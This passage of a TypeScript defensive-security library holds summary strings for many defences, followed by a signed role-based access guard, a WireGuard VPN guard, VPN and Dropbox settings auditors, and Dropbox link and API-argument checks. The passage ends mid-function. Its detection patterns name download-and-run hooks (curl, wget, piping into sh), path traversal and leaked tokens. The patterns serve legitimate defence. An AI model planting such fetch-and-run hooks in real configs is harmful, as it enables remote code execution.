  "SQL injection defence: parameterised queries everywhere, least-privilege DB account, database never internet-facing, generic DB errors, backups + audit logging.",
  "Exploit-exposure management: patch criticals in days, EDR everywhere, disable SMBv1, RDP/database/management ports never internet-facing, retire end-of-life software.",
  "Phone privacy: discoverability-by-number off, carrier PIN + port/SIM freeze, passkeys over SMS 2FA, data-broker opt-outs, masked numbers, rate-limited generic lookup responses.",
  "Subdomain hygiene: inventory with owners, no dangling DNS/CNAMEs, dev/staging/admin VPN+MFA only, no wildcard serving content, AXFR restricted, CAA + DNSSEC, CT-log monitoring.",
  "Attack surface: deny-by-default firewall, only intended ports public, remote/admin/database/ICS never internet-exposed, ASM inventory with owners, cert/CT monitoring.",
  "Safe malware analysis: disposable isolated VM/sandbox only, host-only/no network, snapshots + revert, no shared folders/credentials, hash-first, quarantine vault.",
  "Static analysis: read-only inspection (hash, headers, strings, imports, entropy, rules), macros blocked, decoded payloads never run, clean scan is not proof of safety.",
  "Scam defence: SPF/DKIM/DMARC p=reject, callback verification for bank-detail changes, dual payment approval, MFA/passkeys, scam training, report to bank/Scamwatch.",
  "User-access agent security: agent-like access to account/settings/billing needs fresh signed user 2FA + signed per-agent identity, human approval for sensitive changes, short-lived scoped tokens, instant revocation, hashed audit logging.",
  "AI agent swarm defence: per-agent identity + scoped tokens, tool allowlists, human approval for dangerous tools, per-agent + global rate/cost/concurrency caps, sandboxing, egress allowlist, signed agent audit log, owner kill switch auto-engaging on swarm correlation.",
  "User privacy (BlackTrace-style OSINT): unique usernames + email aliases, private profiles, passkeys, breach alerts + fast rotation, data-broker opt-outs, strip photo EXIF/GPS, delete old accounts, never publish personal email/phone/address.",
  "Video-tools defence: asset/service baseline + unknown-device alerts (Nmap), TLS everywhere + capture minimisation (Wireshark/mitmproxy), WPA3 + WPS off (Aircrack-ng), username/profile hygiene (Sherlock), parameterised queries (sqlmap), provenance + corroboration for media (MoneyPrinterTurbo/watermark removal), callback + code words never voice auth (Chatterbox), server-side secrets + short-lived tokens (reverse engineering).",
  "VPN defence: split-tunnel /32 peers, one named expiring peer per device, preshared keys, device assertion/mTLS, MFA behind the VPN, DNS/IPv6 leak tests, key rotation + same-day revocation.",
  "Dropbox/cloud defence: HMAC webhook verification + replay dedupe/idempotency, app-folder least-privilege scopes, shared-link audits with expiry/passwords, content-hash integrity, token rotation.",
  "WhatsApp takeover defence: two-step verification PIN + recovery email, linked-device reviews, never share registration/pairing codes, carrier PIN + port/SIM freeze, encrypted backups, phone/app lock, privacy settings tight.",
  "Defence-tools hygiene: Vulhub/Exegol isolated labs only, local CyberChef (never paste secrets), TruffleHog CI + rotate leaks, Sigma tuned/tested, SysReptor reports access-controlled, capa corroborated, authorised scope only.",
  "Mobile compromise (MVT-style): automatic OS/app updates, Lockdown Mode/advanced protection if at risk, regular reboots, remove unknown profiles/MDM/apps, no jailbreak/root/sideloading, encrypted backups, strong passcode + phone biometric passkeys (double layer phone-only for sensitive areas), forensic reports/device IDs encrypted + least-privilege.",
  "ARTEX / autonomous AI-hacking defence: tool allowlists + human approval for dangerous tools, per-agent signed identity + scoped tokens, sandboxing, egress allowlist, rate/cost/concurrency caps, prompt-injection testing, signed agent audit log, owner kill switch auto-engaging on swarm — merged across AI Defence, Agent Swarm (Recon/Credential/Action), Exploit and Secret/Shell layers.",
  "Military-style command defence: two-person rule (commander + different approver) with fresh signed orders for critical actions, need-to-know compartments with signed clearance, break-glass with written reason + minutes-long expiry + single-use nonce + owner alert, hash-chained audit shipped to WORM storage, GREEN/AMBER/RED/LOCKDOWN posture from denial rate, drills and access reviews. Style only — not a military certification.",
  "Anti-malware program defence: real-time anti-malware + EDR with tamper protection on every device, automatic updates/patch criticals in days, block internet macros, least-privilege daily accounts, download/attachment/upload scanning with quarantine review, app allowlisting + official stores only, USB autorun off, immutable/offline backups + restore drills, phishing training.",
  "Eagle OSINT (one-seed dossier) defence: unique usernames per site, per-site email aliases, private profiles + hidden friends list, passkeys/2FA, breach alerts + fast rotation, data-broker/people-search opt-outs rechecked quarterly, strip photo EXIF/GPS, delete old accounts, masked/relay numbers, search your own name/username/email like an attacker would and fix what shows.",
  "Deep-HLR phone OSINT defence: personal number private + masked/relay numbers, carrier PIN + port/SIM freeze, passkeys over SMS, discoverability-by-number off, data-broker opt-outs, HLR/number lookups authenticated + rate-limited with generic enumeration-safe responses.",
];


// ===== AAA TOP LAYER: Authentication, Authorization, Accounting =====
// Sits on top of the six firewall layers, military-grade *style* defence:
// zero-trust (verify every request), fail-closed, least-privilege, and a
// signed accounting record of every AAA decision. Honest limit: this is a
// style of engineering, NOT a military certification, accreditation or
// government approval — no such claim is made anywhere in this package.
export type AaaRoleRule = { pathPrefix: string; methods?: string[]; roles: string[] };
export type AaaOptions = {
  protectedPaths?: string[];          // require an authenticated identity
  roleRules?: AaaRoleRule[];          // least-privilege role gates
  roleKeyEnv?: string;                // env var holding the assertion HMAC key
  mode?: "enforce" | "monitor";
};
export type AaaDecision = { allow: boolean; status?: number; identityHash: string;
  authenticated: boolean; role?: string; reasons: string[] };

// Your app (after it verifies the user's session) asserts the role with an
// HMAC signature so clients cannot forge it:
//   x-xgo-role: admin
//   x-xgo-role-ts: <unix ms>
//   x-xgo-role-sig: signRoleAssertion(key, role, ts, identityHash)
export function signRoleAssertion(key: string, role: string, ts: number,
  identityHash: string): string {
  return createHmac("sha256", key).update(`${role}.${ts}.${identityHash}`).digest("hex");
}

export class AaaGuard {
  private options: AaaOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, unauthenticated: 0, unauthorized: 0 };
  constructor(options: AaaOptions = {}, alert: Alert = (m) => console.warn("[aaa]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private identity(headers: Record<string, string | string[] | undefined>): string {
    const auth = String(headers.authorization ?? "");
    const cookie = String(headers.cookie ?? "");
    const session = /(?:session|sid|auth|token|mfa)[^=;]*=([^;]+)/i.exec(cookie)?.[1] ?? "";
    const material = auth || session;
    // Only a short hash is ever kept/logged — never the credential itself.
    return material ? createHash("sha256").update(material).digest("hex").slice(0, 16) : "";
  }
  decide(input: { ip?: string; method?: string; path?: string;
    headers?: Record<string, string | string[] | undefined>; now?: number;
    skipAuthentication?: boolean }): AaaDecision {
    const headers = input.headers ?? {};
    const method = String(input.method || "GET").toUpperCase();
    const path = normalizePath(input.path || "/");
    const identityHash = this.identity(headers);
    const authenticated = Boolean(identityHash);
    const reasons: string[] = [];
    let status: number | undefined;
    // Authentication: protected areas require an identity, fail closed.
    const protectedPaths = this.options.protectedPaths ??
      ["/admin", "/api/admin", "/account", "/settings", "/api/account", "/api/settings"];
    const isProtected = protectedPaths.some((prefix) =>
      path === normalizePath(prefix) || path.startsWith(normalizePath(prefix) + "/"));
    if (isProtected && !authenticated && !input.skipAuthentication) {
      reasons.push("unauthenticated access to protected area"); status = 401;
      this.counts.unauthenticated++;
    }
    // Authorization: least-privilege role rules, role proven by HMAC
    // assertion from your own app — never trusted from the client alone.
    let role: string | undefined;
    const rules = (this.options.roleRules ?? []).filter((rule) =>
      (path === normalizePath(rule.pathPrefix) ||
       path.startsWith(normalizePath(rule.pathPrefix) + "/")) &&
      (!rule.methods || rule.methods.map((m) => m.toUpperCase()).includes(method)));
    if (rules.length && !status) {
      const key = process.env[this.options.roleKeyEnv ?? "AAA_KEY"] ?? "";
      const claimed = String(headers["x-xgo-role"] ?? "");
      const ts = Number(headers["x-xgo-role-ts"] ?? 0);
      const sig = String(headers["x-xgo-role-sig"] ?? "");
      const now = input.now ?? Date.now();
      const expected = key && claimed && identityHash
        ? signRoleAssertion(key, claimed, ts, identityHash) : "";
      const sigOk = Boolean(expected && sig.length === expected.length &&
        timingSafeEqual(Buffer.from(sig), Buffer.from(expected)));
      if (!key) { reasons.push("role rules configured but AAA key missing"); status = 503; }
      else if (!sigOk || Math.abs(now - ts) > 300_000) {
        reasons.push("missing, forged or stale role assertion"); status = 403;
      } else if (!rules.some((rule) => rule.roles.includes(claimed))) {
        reasons.push("role " + claimed + " not authorised for this area"); status = 403;
      } else role = claimed;
      if (status === 403) this.counts.unauthorized++;
    }
    const allow = !status || this.options.mode === "monitor";
    // Accounting: every denial, and every protected-area access, is recorded
    // (identity as hash only) into the signed audit log via the alert hook.
    if (!allow || isProtected || rules.length) {
      this.alert(`AAA ${allow ? "ALLOW" : "DENY"} ${method} ${path} from ${input.ip ?? "?"} ` +
        `identity ${identityHash || "anonymous"}${role ? " role " + role : ""}` +
        (reasons.length ? ": " + reasons.join("; ") : ""));
    }
    if (allow) this.counts.allowed++; else this.counts.denied++;
    return { allow, status: allow ? undefined : status, identityHash, authenticated, role, reasons };
  }
}


// ===== VPN GUARD: built-in WireGuard security, zero-trust =====
// Military-grade *style* (zero-trust, fail-closed, least-privilege) — not a
// military certification. Being "on the VPN" is necessary, not sufficient:
// peers are named, expiring, revocable, path-scoped, and can be required to
// present a signed device assertion so a stolen VPN address alone is not
// enough. Trusted/public allowlists do NOT bypass the VPN for protected areas.
export type VpnPeer = { name: string; ip: string; expiresAt?: string;
  notBefore?: string; revoked?: boolean; allowedPathPrefixes?: string[];
  methods?: string[]; requireDeviceAssertion?: boolean };
export type VpnOptions = { mode?: "enforce" | "monitor"; networks?: string[];
  peers?: VpnPeer[]; protectedPaths?: string[]; requireForPersistence?: boolean;
  requireDeviceAssertion?: boolean; deviceKeyEnv?: string };
export type VpnDecision = { allow: boolean; required: boolean; status?: number;
  peer?: string; reasons: string[] };
export function signVpnDeviceAssertion(key: string, peer: string, ts: number,
  nonce: string): string {
  return createHmac("sha256", key).update(`vpn.${peer}.${ts}.${nonce}`).digest("hex");
}
export class VpnGuard {
  private options: VpnOptions; private alert: Alert;
  private seenNonces = new Map<string, number>();
  private counts = { allowed: 0, denied: 0, notRequired: 0 };
  constructor(options: VpnOptions = {}, alert: Alert = (m) => console.warn("[vpn]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  configured(): boolean {
    return Boolean(this.options.networks?.length || this.options.peers?.length);
  }
  decide(input: { ip?: string; method?: string; path?: string; persistence?: boolean;
    headers?: Record<string, string | string[] | undefined>; now?: number;
    protectedPaths?: string[] }): VpnDecision {
    const ip = String(input.ip || "").replace(/^::ffff:/, "");
    const method = String(input.method || "GET").toUpperCase();
    const path = normalizePath(input.path || "/");
    const now = input.now ?? Date.now();
    const prefixes = [...(this.options.protectedPaths ??
        ["/admin", "/api/admin", "/account", "/settings"]),
      ...(input.protectedPaths ?? [])];
    const required = this.configured() && (prefixes.some((p) =>
      path === normalizePath(p) || path.startsWith(normalizePath(p) + "/")) ||
      (input.persistence === true && this.options.requireForPersistence !== false));
    if (!required) { this.counts.notRequired++; return { allow: true, required: false, reasons: [] }; }
    const reasons: string[] = [];
    const networks = this.options.networks?.length ? this.options.networks : ["10.8.0.0/24"];
    if (!networks.some((cidr) => ipInCidr(ip, cidr))) {
      reasons.push("protected area requires the VPN (source not in VPN network)");
    }
    let peer: VpnPeer | undefined;
    if (!reasons.length && this.options.peers?.length) {
      peer = this.options.peers.find((p) =>
        ipInCidr(ip, p.ip.includes("/") ? p.ip : p.ip + (p.ip.includes(":") ? "/128" : "/32")));
      if (!peer) reasons.push("VPN address is not a named peer");
      else if (peer.revoked) reasons.push("VPN peer " + peer.name + " is revoked");
      else if (peer.notBefore && Date.parse(peer.notBefore) > now) {
        reasons.push("VPN peer " + peer.name + " is not active yet");
      } else if (peer.expiresAt && Date.parse(peer.expiresAt) <= now) {
        reasons.push("VPN peer " + peer.name + " has expired");
      } else if (peer.methods?.length &&
          !peer.methods.map((m) => m.toUpperCase()).includes(method)) {
        reasons.push("VPN peer " + peer.name + " may not use " + method);
      } else if (peer.allowedPathPrefixes?.length && !peer.allowedPathPrefixes.some((p) =>
          path === normalizePath(p) || path.startsWith(normalizePath(p) + "/"))) {
        reasons.push("VPN peer " + peer.name + " is not scoped to this area");
      }
    }
    if (!reasons.length &&
        (this.options.requireDeviceAssertion || peer?.requireDeviceAssertion)) {
      const headers = input.headers ?? {};
      const claimed = String(headers["x-xgo-vpn-peer"] ?? "");
      const ts = Number(headers["x-xgo-vpn-ts"] ?? 0);
      const nonce = String(headers["x-xgo-vpn-nonce"] ?? "");
      const sig = String(headers["x-xgo-vpn-sig"] ?? "");
      const key = process.env[this.options.deviceKeyEnv ?? "VPN_DEVICE_KEY"] ?? "";
      const expected = key && claimed && nonce
        ? signVpnDeviceAssertion(key, claimed, ts, nonce) : "";
      const sigOk = Boolean(expected && sig.length === expected.length &&
        timingSafeEqual(Buffer.from(sig), Buffer.from(expected)));
      for (const [n, t] of this.seenNonces) if (now - t > 600_000) this.seenNonces.delete(n);
      if (!key) reasons.push("device assertion required but VPN device key missing");
      else if (!sigOk || Math.abs(now - ts) > 300_000) {
        reasons.push("missing, forged or stale VPN device assertion");
      } else if (peer && claimed !== peer.name) {
        reasons.push("device assertion does not match the VPN peer");
      } else if (this.seenNonces.has(nonce)) {
        reasons.push("VPN device assertion replayed");
      } else this.seenNonces.set(nonce, now);
      if (!peer && claimed) peer = { name: claimed, ip };
    }
    const denied = reasons.length > 0;
    const allow = !denied || this.options.mode === "monitor";
    if (denied) {
      this.alert(`VPN ${allow ? "MONITOR would deny" : "DENY"} ${method} ${path} from ${ip}: ` +
        reasons.join("; "));
    }
    if (allow) this.counts.allowed++; else this.counts.denied++;
    return { allow, required: true, status: allow ? undefined : 403,
      peer: peer?.name, reasons };
  }
}
// Audit a WireGuard config you own. Flags broad routing (leak/overreach),
// missing preshared key, non-/32 peers, public DNS in a split tunnel,
// embedded private keys in a file you might share, and weak keepalive.
export function auditWireGuardConfig(text: string): { issues: string[]; peers: number } {
  const issues: string[] = [];
  const sections = String(text || "").split(/^\[/m).map((s) => s.trim()).filter(Boolean);
  let peers = 0;
  const seenPublicKeys = new Set<string>();
  const seenAllowed = new Set<string>();
  for (const section of sections) {
    const kind = section.split("]")[0].toLowerCase();
    const get = (name: string) =>
      new RegExp("^" + name + "\\s*=\\s*(.+)$", "mi").exec(section)?.[1]?.trim() ?? "";
    if (kind === "peer") {
      peers++;
      const publicKey = get("PublicKey");
      if (!publicKey) issues.push("peer missing PublicKey");
      else if (seenPublicKeys.has(publicKey)) {
        issues.push("duplicate peer PublicKey — one key per device, never share a peer");
      } else seenPublicKeys.add(publicKey);
      const allowed = get("AllowedIPs");
      for (const entry of allowed.split(",").map((x) => x.trim()).filter(Boolean)) {
        if (seenAllowed.has(entry)) {
          issues.push("overlapping/duplicate AllowedIPs across peers: " + entry);
        } else seenAllowed.add(entry);
      }
      if (!allowed) issues.push("peer missing AllowedIPs");
      if (/(?:^|,)\s*0\.0\.0\.0\/0|(?:^|,)\s*::\/0/.test(allowed)) {
        issues.push("peer routes ALL traffic (0.0.0.0/0) — use split-tunnel /32 for admin-only VPN");
      } else if (allowed && !/\/(?:32|128)(?:,|$)/.test(allowed.replace(/\s/g, "") + ",")) {
        issues.push("peer AllowedIPs is broader than a single host (/32 or /128)");
      }
      if (!get("PresharedKey")) issues.push("peer missing PresharedKey (post-quantum defence-in-depth)");
      if (get("Endpoint") && !/:\d+$/.test(get("Endpoint"))) issues.push("endpoint missing port");
      if (/^Endpoint\s*=\s*(?:\d{1,3}\.){3}\d{1,3}:\d+/mi.test(section)) {
        issues.push("endpoint is a raw IP — a hostname you control survives server moves");
      }
      const keepalive = Number(get("PersistentKeepalive") || 0);
      if (keepalive > 60) issues.push("PersistentKeepalive over 60s weakens NAT/firewall posture");
    }
    if (kind === "interface") {
      if (get("PrivateKey")) issues.push("config contains a PrivateKey — treat the file as a secret, never commit/share it");
      const dns = get("DNS");
      if (dns && /(?:8\.8\.8\.8|1\.1\.1\.1|9\.9\.9\.9)/.test(dns)) {
        issues.push("public DNS resolver in VPN config — DNS leak risk; use your own resolver");
      }
      if (/^SaveConfig\s*=\s*true/mi.test(section)) {
        issues.push("SaveConfig=true can silently persist runtime peer changes");
      }
      const mtu = Number(get("MTU") || 0);
      if (mtu && (mtu < 1200 || mtu > 1500)) issues.push("unusual MTU — fragmentation/black-hole risk");
      const address = get("Address");
      if (address && !/\/(?:32|128)(?:,|$)/.test(address.replace(/\s/g, "") + ",")) {
        issues.push("interface Address broader than /32 (or /128) — one host address per peer");
      }
      // Script hooks run as root on wg-quick up/down. Our generated server
      // script uses narrow PostUp/PostDown firewall rules deliberately;
      // anything broader (forwarding/NAT/downloads) is a red flag in a
      // config someone handed you — review every hook line by hand.
      for (const hook of ["PreUp", "PostUp", "PreDown", "PostDown"]) {
        const value = get(hook);
        if (!value) continue;
        if (/ip_forward\s*=\s*1|MASQUERADE|iptables\s+-t\s+nat|curl|wget|\|\s*(?:ba)?sh\b/.test(value)) {
          issues.push(hook + " enables forwarding/NAT or downloads code — admin-only VPN must not route or fetch");
        } else if (hook.startsWith("Pre")) {
          issues.push(hook + " script hook present — review it; imported configs should not run commands");
        }
      }
      if (/^Table\s*=\s*off/mi.test(section)) {
        issues.push("Table=off — routes are manual; confirm traffic really enters the tunnel (leak risk)");
      }
    }
  }
  if (!peers) issues.push("no [Peer] section found");
  return { issues, peers };
}


// Scored audit of YOUR OWN VPN settings (text/JSON export, never private
// keys or preshared keys). Military-grade *style*: zero-trust, fail-closed,
// least-privilege engineering — not a military certification/accreditation.
export function auditVpnSettings(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/admin[^.\n]{0,40}(?:public|internet|open to (?:the )?world)|remote\s*admin[^.\n]{0,30}(?:on|enabled|public)/,
    "critical", "admin reachable from the public internet",
    "Admin VPN-only (+ MFA/2FA); public allowlists must not bypass the VPN");
  exposed(/\bshared\s+(?:peer|config|key|account)|one\s+(?:config|key)\s+for\s+(?:everyone|all|the team)/,
    "critical", "shared VPN peer/config — one leak compromises everyone",
    "One named peer + key pair per person/device; revoke individually");
  exposed(/private\s*key[^.\n]{0,40}(?:git|github|email|shared|committed|cloud drive|dropbox)/,
    "critical", "private key stored/shared insecurely",
    "Keys stay on the device, file mode 600, never in Git/email/cloud drives; rotate if exposed");
  exposed(/full[\s-]?tunnel|0\.0\.0\.0\/0|::\/0/,
    "high", "full-tunnel routing for an admin VPN — over-broad reach",
    "Split tunnel: AllowedIPs only the admin server /32 (and /128 for IPv6)");
  exposed(/dns\s*(?:leak|[:=]\s*(?:8\.8\.8\.8|1\.1\.1\.1|9\.9\.9\.9))|ipv6\s*(?:leak|unfiltered|bypass)/,
    "high", "DNS/IPv6 leak risk around the tunnel",
    "Own resolver inside the tunnel; IPv6 in-tunnel or blocked, never silently bypassing");
  exposed(/no\s+(?:peer\s+)?expiry|peers?\s+never\s+expire|expiry\s*(?:off|disabled|none)/,
    "high", "peers never expire",
    "Expiry on every peer (notBefore + expiresAt); renew deliberately, revoke leavers same day");
  exposed(/no\s+(?:mfa|2fa|two[\s-]?factor)|mfa\s*(?:off|disabled)/,
    "high", "VPN without MFA/2FA behind it",
    "VPN is one layer: MFA/passkeys + fresh 2FA step-up for admin/persistence changes");
  exposed(/kill[\s-]?switch\s*(?:off|disabled|none)|no\s+kill[\s-]?switch/,
    "medium", "no client kill switch — traffic can leak if the tunnel drops",
    "Client kill switch / always-on VPN for admin devices; test by dropping the tunnel");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/split[\s-]?tunnel|allowedips[^.\n]{0,30}\/(?:32|128)/, "high",
    "no split-tunnel /32 scoping mentioned", "AllowedIPs = admin server only (/32, /128)");
  missing(/named\s+peers?|peer\s+per\s+(?:person|device)|one\s+peer\s+per/, "high",
    "no named per-device peers mentioned", "Named, expiring, revocable, path/method-scoped peers");
  missing(/preshared\s*key|psk/, "medium",
    "no preshared key mentioned", "PresharedKey per peer (post-quantum defence-in-depth)");
  missing(/device\s+assertion|mtls|client\s+certificate/, "medium",
    "no device assertion/mTLS mentioned", "Signed device assertion so a stolen VPN address alone is not enough");
  missing(/key\s+rotation|rotate\s+keys|revoke|revocation/, "high",
    "no key rotation/revocation process mentioned", "Rotate keys on a schedule; revoke lost/leaver devices immediately");
  missing(/mfa|2fa|passkey/, "high",
    "no MFA/2FA behind the VPN mentioned", "MFA/passkeys + fresh step-up for sensitive changes");
  missing(/dns/, "medium",
    "DNS handling not mentioned", "Own resolver in-tunnel; check DNS + IPv6 leak tests pass");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
// Scored audit of YOUR OWN Dropbox/cloud settings (text/JSON export, never
// tokens or app secrets). Same military-grade *style*, honestly not a
// certification: verify signatures, least privilege, fail closed.
export function auditDropboxSettings(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium", reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/(?:access\s+)?token[^.\n]{0,40}(?:git|github|committed|in\s+(?:code|the\s+repo|chat|email)|shared\s+with\s+everyone)/,
    "critical", "Dropbox token in code/Git/chat — treat as compromised",
    "Revoke + rotate the token; secrets in env/secret manager only, never logged");
  exposed(/webhook[^.\n]{0,50}(?:no|without|skip\w*|not)\s+(?:signature|verification)|signature\s*(?:check\s*)?(?:off|disabled|skipped)/,
    "critical", "webhooks accepted without signature verification",
    "Verify X-Dropbox-Signature HMAC over the raw body, timing-safe, fail closed");
  exposed(/public\s+(?:shared\s+)?links?[^.\n]{0,40}(?:password|secret|backup|payroll|tax|passport|bank|credential|wallet)/,
    "critical", "sensitive files on public shared links",
    "Private/team-only sharing, link passwords + expiry where available; audit old links");
  exposed(/full[\s-]?access\s+(?:app|token|scope)|app\s+folder\s*(?:off|disabled)|all\s+files\s+access/,
    "high", "over-broad Dropbox app access (full account, not app folder)",
    "Least privilege: app-folder access + minimum scopes; separate app per integration");
  exposed(/team\s+(?:admin|impersonation)\s+headers?[^.\n]{0,40}(?:client|browser|user)|select[\s-]?(?:user|admin)[^.\n]{0,30}from\s+(?:client|browser)/,
    "high", "team impersonation headers trusted from clients",
    "Dropbox-API-Select-User/Admin/Path-Root only from your server code, never browsers");
  exposed(/dl=1|raw=1|forced?\s+download\s+links?/,
    "medium", "forced-download links bypass preview checks",
    "Preview links (dl=0); rewrite forced-download redirects; scan downloads");
  exposed(/no\s+(?:mfa|2fa|two[\s-]?factor)|mfa\s*(?:off|disabled)/,
    "high", "Dropbox account without MFA/2FA",
    "MFA/passkey on every Dropbox + team admin account; SSO where available");
  const missing = (present: RegExp, severity: "high" | "medium", reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/webhook\s+signature|hmac|verify\s+(?:the\s+)?signature/, "high",
    "no webhook signature verification mentioned", "HMAC-verify raw webhook bodies, fail closed");
  missing(/replay|idempoten|dedupe|duplicate\s+(?:event|delivery)/, "medium",
    "no webhook replay/idempotency handling mentioned",
    "Dropbox signatures carry no timestamp — dedupe deliveries + make handlers idempotent");
  missing(/least[\s-]?privilege|app[\s-]?folder|minimum\s+scopes?|scoped\s+token/, "high",
    "no least-privilege scoping mentioned", "App-folder + minimum scopes, short-lived tokens where possible");
  missing(/link\s+(?:audit|review|expiry|password)|shared[\s-]?link\s+(?:audit|review)/, "high",
    "no shared-link audit/expiry mentioned", "Audit shared links regularly; expiry + password; kill stale links");
  missing(/content[\s-]?hash|integrity\s+check|checksum/, "medium",
    "no content-integrity checking mentioned", "Verify dropboxContentHash() after transfers that matter");
  missing(/token\s+rotation|rotate\s+(?:tokens?|secrets?)|revoke/, "medium",
    "no token/secret rotation mentioned", "Rotate app secret + tokens on schedule and on any suspicion");
  missing(/mfa|2fa|passkey|sso/, "high",
    "no MFA/SSO mentioned", "MFA/passkeys/SSO on Dropbox and team admins");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}

// ===== DROPBOX GUARD: cloud-server / shared-link defence =====
// Defensive only, for your own Dropbox/app: webhook signature verification,
// shared-link risk audit, Dropbox-API-Arg path-traversal/injection checks,
// team-header spoof stripping, and Dropbox content-hash integrity. It never
// accesses anyone else's Dropbox and tokens are never logged.
export type DropboxOptions = { mode?: "enforce" | "monitor";
  webhookPaths?: string[]; appSecretEnv?: string;
  blockSensitivePublicLinks?: boolean; allowedTeamHeaders?: boolean };
export function verifyDropboxWebhookSignature(rawBody: Buffer | string,
  signature: string, secret: string): boolean {
  if (!secret || !/^[0-9a-f]{64}$/i.test(String(signature || ""))) return false;
  const expected = createHmac("sha256", secret)
    .update(typeof rawBody === "string" ? Buffer.from(rawBody) : rawBody).digest("hex");
  return timingSafeEqual(Buffer.from(String(signature).toLowerCase()),
    Buffer.from(expected));
}
export function dropboxWebhookChallenge(query: string): string | undefined {
  const challenge = new URLSearchParams(String(query || "").replace(/^\?/, ""))
    .get("challenge") ?? "";
  // Echo only a plain token — never reflect markup back to a browser.
  return /^[A-Za-z0-9._-]{1,256}$/.test(challenge) ? challenge : undefined;
}
// Dropbox content_hash: SHA-256 of concatenated SHA-256 of each 4 MiB block.
export function dropboxContentHash(bytes: Buffer): string {
  const blockHashes: Buffer[] = [];
  for (let offset = 0; offset < bytes.length; offset += 4_194_304) {
    blockHashes.push(createHash("sha256")
      .update(bytes.subarray(offset, offset + 4_194_304)).digest());
  }
  if (!blockHashes.length) blockHashes.push(createHash("sha256").update("").digest());
  return createHash("sha256").update(Buffer.concat(blockHashes)).digest("hex");
}
const DROPBOX_SENSITIVE_NAME =
  /(?:password|passwd|secret|private[-_ ]?key|id_rsa|\.pem$|\.key$|backup|payroll|tax|passport|bank|credential|token|wallet|seed[-_ ]?phrase)/i;
export function auditDropboxLink(raw: string): { ok: boolean; issues: string[]; kind?: string } {
  const issues: string[] = [];
  let url: URL;
  try { url = new URL(String(raw || "")); } catch { return { ok: false, issues: ["not a valid URL"] }; }
  const host = url.hostname.toLowerCase();
  if (url.protocol !== "https:") issues.push("Dropbox link is not HTTPS");
  if (url.username || url.password) issues.push("link embeds credentials");
  if (!["dropbox.com", "www.dropbox.com", "dl.dropboxusercontent.com"].includes(host)) {
    issues.push("host is not Dropbox (possible look-alike/phishing link)");
    return { ok: false, issues };
  }
  let kind = "other";
  if (/^\/scl\/(?:fi|fo)\//.test(url.pathname)) kind = "shared-link";
  else if (/^\/s\//.test(url.pathname)) kind = "legacy-shared-link";
  else if (host === "dl.dropboxusercontent.com") kind = "direct-download";
  if (kind === "shared-link" && !url.searchParams.get("rlkey")) {
    issues.push("shared link missing rlkey (may be incomplete or tampered)");
  }
  if (url.searchParams.get("dl") === "1" || url.searchParams.get("raw") === "1") {
    issues.push("link forces direct download (dl=1/raw=1), bypassing preview checks");
  }
  for (const key of url.searchParams.keys()) {
    if (/^(?:access_token|token|api_key|secret|password)$/i.test(key)) {
      issues.push("link carries a credential in the query string (" + key + ") — rotate it");
    }
  }
  if (host.startsWith("xn--")) issues.push("punycode host — possible look-alike");
  const decodedPath = (() => { try { return decodeURIComponent(url.pathname); }
    catch { return url.pathname; } })();
  const name = decodedPath.split("/").pop() ?? "";
  if (DROPBOX_SENSITIVE_NAME.test(decodedPath) &&
      !DROPBOX_SENSITIVE_NAME.test(name)) {
    issues.push("public link path looks sensitive: " + decodedPath.slice(0, 60));
  }
  if (DROPBOX_SENSITIVE_NAME.test(name)) {
    issues.push("public link filename looks sensitive: " + name.slice(0, 60));
  }
  if (/\.(?:exe|dll|msi|bat|cmd|ps1|sh|jar|scr|com|iso|img|dmg|pkg|apk|hta|vbs|js|wsf)$/i.test(name)) {
    issues.push("public link delivers an executable file");
  }
  return { ok: issues.length === 0, issues, kind };
}
export function inspectDropboxApiArg(header: string): { ok: boolean; issues: string[] } {
  const issues: string[] = [];
  let arg: any;
  try { arg = JSON.parse(String(header || "")); }
  catch { return { ok: false, issues: ["Dropbox-API-Arg is not valid JSON"] }; }
  // Walk the whole structure: paths and visibility asks hide in nested
  // entries (batch moves, sharing settings), not only at the top level.
  const walk = (value: any, key: string, depth: number): void => {
    if (depth > 6 || value === null || value === undefined) return;
    if (typeof value === "string") {
      if (/^(?:path|from_path|to_path)$/.test(key) &&
          (value.includes("..") || value.includes("\\") || value.includes("\0") ||
           (value && !value.startsWith("/")))) {
        issues.push("Dropbox path traversal or non-absolute path");
      }
      if (/^(?:requested_visibility|access_level|visibility)$/.test(key) &&
          /^(?:public|anyone|anyone_with_link)$/i.test(value)) {
        issues.push("request asks for public visibility");
      }
      if (key === "mode" && value === "overwrite") {
        issues.push("upload mode overwrite (silent replacement of existing file)");
      }
      return;
    }
    if (Array.isArray(value)) { for (const item of value) walk(item, key, depth + 1); return; }
    if (typeof value === "object") {
      if (value[".tag"] === "overwrite" && key === "mode") {
        issues.push("upload mode overwrite (silent replacement of existing file)");
      }
      for (const [k, v] of Object.entries(value)) walk(v, k, depth + 1);
    }
  };
  walk(arg, "", 0);
